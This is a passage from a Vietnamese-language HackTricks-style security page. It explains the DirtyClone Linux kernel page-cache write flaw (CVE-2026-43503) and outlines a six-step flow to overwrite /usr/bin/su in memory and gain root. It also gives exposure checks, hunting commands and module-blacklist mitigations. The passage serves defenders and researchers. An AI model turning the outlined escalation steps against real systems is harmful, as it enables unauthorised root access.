DirtyClone (CVE-2026-43503) cho thấy một biến thể khác của cùng mô hình **ghi vào root chỉ qua bộ nhớ đệm trang** , nhưng lần này đích ghi là **giải mã IPsec ESP** thay vì `AF_ALG`.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

Kỹ thuật quan trọng là **bước làm sai lệch siêu dữ liệu**:

- `splice()` đặt một **trang bộ nhớ đệm chỉ đọc, được ánh xạ với tệp** vào gói ESP-in-UDP
- biện pháp giảm thiểu DirtyFrag ban đầu gắn thẻ skb đó bằng `SKBFL_SHARED_FRAG` để `esp_input()` **sao chép trước khi giải mã**
- netfilter `TEE` nhân đôi gói tin thông qua `nf_dup_ipv4()` -> `__pskb_copy_fclone()`
- bản sao giữ nguyên **tham chiếu đến page cache vật lý** nhưng làm mất `SKBFL_SHARED_FRAG`
- sau đó `esp_input()` xem bản sao là an toàn và thực hiện **giải mã `cbc(aes)` tại chỗ** trên trang được ánh xạ từ tệp

Vì vậy, bài học rộng hơn CVE này dành cho người đánh giá là: nếu một biện pháp giảm thiểu dựa vào **siêu dữ liệu skb/trang** để quyết định liệu thao tác có phải sao chép trước hay không, thì bất kỳ **đường dẫn sao chép/nhân bản nào giữ nguyên trang nền nhưng làm mất siêu dữ liệu** đều có thể âm thầm mở lại khả năng ghi.

Luồng khai thác thường gặp:

1. dùng `unshare(CLONE_NEWUSER | CLONE_NEWNET)` để có **`CAP_NET_ADMIN` bên trong một không gian tên mạng riêng**
2. bật loopback và cài quy tắc **`TEE` của netfilter** trong `mangle/OUTPUT`
3. cài đặt **các SA truyền tải XFRM ESP** qua `NETLINK_XFRM`
4. mã hóa mỗi từ 4 byte mục tiêu vào trường `seq_hi` của SA (mẹo chọn từ của DirtyFrag)
5. gửi gói ESP-in-UDP đã ghép để **bản sao TEE** đi tới `esp_input()` và giải mã **tại chỗ**
6. lặp lại cho đến khi bản sao trong page cache của `/usr/bin/su` hoặc một tệp thực thi đặc quyền khác chứa mã do kẻ tấn công kiểm soát

Về mặt vận hành, tác động giống ví dụ `AF_ALG`: tệp trên đĩa vẫn nguyên vẹn, nhưng `execve()` sử dụng **các byte page cache đã bị sửa đổi** và cấp quyền root.<sup>[[8]](#references)[[9]](#references)</sup>

Các bước kiểm tra hữu ích để xác định mức độ phơi nhiễm của biến thể này:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

Trong ngắn hạn, việc giảm bề mặt tấn công ở đây cũng phụ thuộc vào đường dẫn cụ thể: nâng cấp lên kernel có chứa `48f6a5356a33` sẽ sửa đường dẫn sao chép, còn chặn tự động tải `xt_TEE` sẽ loại bỏ **bước chuyển đổi cờ** , và chặn `esp4` / `esp6` sẽ loại bỏ **điểm giải mã**.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>Xác định mức độ phơi nhiễm và truy tìm dấu hiệu

Nếu nghi ngờ có lỗi thuộc nhóm này, đừng chỉ dựa vào các bước kiểm tra tính toàn vẹn của đĩa. Hãy xác minh thêm:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

Các giá trị cấu hình dưới đây phân biệt giao diện có thể tải với giao diện được tích hợp sẵn trong kernel; quy tắc xây dựng crypto ánh xạ `CONFIG_CRYPTO_USER_API_AEAD` sang `algif_aead`.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: có thể tải/gỡ tải `algif_aead` dưới dạng mô-đun
- `CONFIG_CRYPTO_USER_API_AEAD=y`: giao diện được tích hợp sẵn trong kernel
- Các tệp nhị phân setuid là mục tiêu phù hợp vì chỉ cần sửa page cache cũng có thể biến một điểm xâm nhập cục bộ thành quyền root

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>Giảm bề mặt tấn công đối với đường dẫn `algif_aead`

Nếu giao diện dễ bị tấn công được cung cấp bởi một mô-đun có thể tải:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

Nếu giao diện được biên dịch vào kernel, một số báo cáo đề xuất chặn đường dẫn khởi tạo bằng:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

Cũng nên ghi nhớ kiểu giảm thiểu này đối với các lỗi LPE khác trong kernel: nếu việc khai thác phụ thuộc vào một giao diện tùy chọn cụ thể, thì vô hiệu hóa hoặc đưa giao diện đó vào danh sách chặn có thể phá vỡ đường khai thác ngay cả trước khi có thể nâng cấp toàn bộ kernel.<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [HTB Bamboo – chiếm quyền một tập lệnh chạy với quyền root trong thư mục PaperCut mà người dùng có thể ghi](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB: Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable: Câu hỏi thường gặp về Copy Fail (CVE-2026-31431)](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [Công bố lỗ hổng CVE-2026-31431 trên Openwall oss-security](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Bản sửa lỗi Linux stable: crypto: algif_aead - Hoàn nguyên về cách hoạt động ngoài vị trí](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
- [6] [Copy Fail — thông báo bảo mật CVE-2026-31431](https://copy.fail/)
- [7] [Bài phân tích kỹ thuật của Theori / Xint](https://xint.io/blog/copy-fail-linux-distributions)
- [8] [Kho lưu trữ / README của DirtyClone](https://github.com/rafaeldtinoco/security/tree/main/exploits/dirtyclone)
- [9] [JFrog: Phân tích và khai thác biến thể LPE DirtyClone trên Linux (CVE-2026-43503)](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [10] [Bản sửa lỗi Linux: net: skb: giữ lại `SKBFL_SHARED_FRAG` trong `__pskb_copy_fclone()` (`48f6a5356a33`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=48f6a5356a33)
- [11] [Biện pháp giảm thiểu trước đó của Linux: đặt `SKBFL_SHARED_FRAG` cho các gói UDP được ghép nối (`f4c50a4034e6`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e6)
- [12] [ld.so(8) — trang hướng dẫn Linux](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [13] [Git Hooks](https://git-scm.com/book/en/v2/Customizing-Git-Git-Hooks)
- [14] [crontab(5) — trang hướng dẫn Linux](https://man7.org/linux/man-pages/man5/crontab.5.html)
- [15] [run-parts(8) — trang hướng dẫn Debian](https://manpages.debian.org/bookworm/debianutils/run-parts.8.en.html)
- [16] [systemd.service](https://github.com/systemd/systemd/blob/main/man/systemd.service.xml)
- [17] [systemd.socket](https://github.com/systemd/systemd/blob/main/man/systemd.socket.xml)
- [18] [systemd.unit](https://github.com/systemd/systemd/blob/main/man/systemd.unit.xml)
- [19] [systemd.exec](https://github.com/systemd/systemd/blob/main/man/systemd.exec.xml)
- [20] [systemd.timer](https://github.com/systemd/systemd/blob/main/man/systemd.timer.xml)
- [21] [binfmt_misc — Tài liệu về nhân Linux](https://www.kernel.org/doc/html/latest/admin-guide/binfmt-misc.html)
- [22] [Liên kết ứng dụng MIME](https://specifications.freedesktop.org/mime-apps/1.0.1/file.html)
- [23] [Đặc tả thông tin MIME dùng chung](https://specifications.freedesktop.org/shared-mime-info/latest-single/)
- [24] [Đặc tả mục nhập màn hình](https://specifications.freedesktop.org/desktop-entry/latest-single/)
- [25] [pspy](https://github.com/DominicBreuker/pspy)
- [26] [Ngôn ngữ Kconfig](https://docs.kernel.org/kbuild/kconfig-language.html)
- [27] [Makefile crypto của Linux](https://raw.githubusercontent.com/torvalds/linux/master/crypto/Makefile)
- [28] [CERT VU#260001: Lỗ hổng bộ nhớ đệm trang AF_ALG trong nhân Linux](https://kb.cert.org/vuls/id/260001)
- [29] [modprobe(8) — trang hướng dẫn Linux](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [30] [0xdf — HTB: Mối liên kết](https://0xdf.gitlab.io/2026/09/02/htb-nexus.html)
- [31] [Git `hash-object` documentation](https://git-scm.com/docs/git-hash-object)
- [32] [Git `ls-tree` documentation](https://git-scm.com/docs/git-ls-tree)
- [33] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [34] [`openat2(2)` — trang hướng dẫn Linux](https://man7.org/linux/man-pages/man2/openat2.2.html)
- [35] [Tài liệu về trình tạo systemd](https://github.com/systemd/systemd/blob/main/man/systemd.generator.xml)
- [36] [Elastic Security Labs — Kỹ thuật phát hiện trên Linux: cơ chế duy trì quyền truy cập](https://www.elastic.co/security-labs/threat-command/primer-on-persistence-mechanisms)
- [37] [0xdf — HTB: Hiểu ý](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
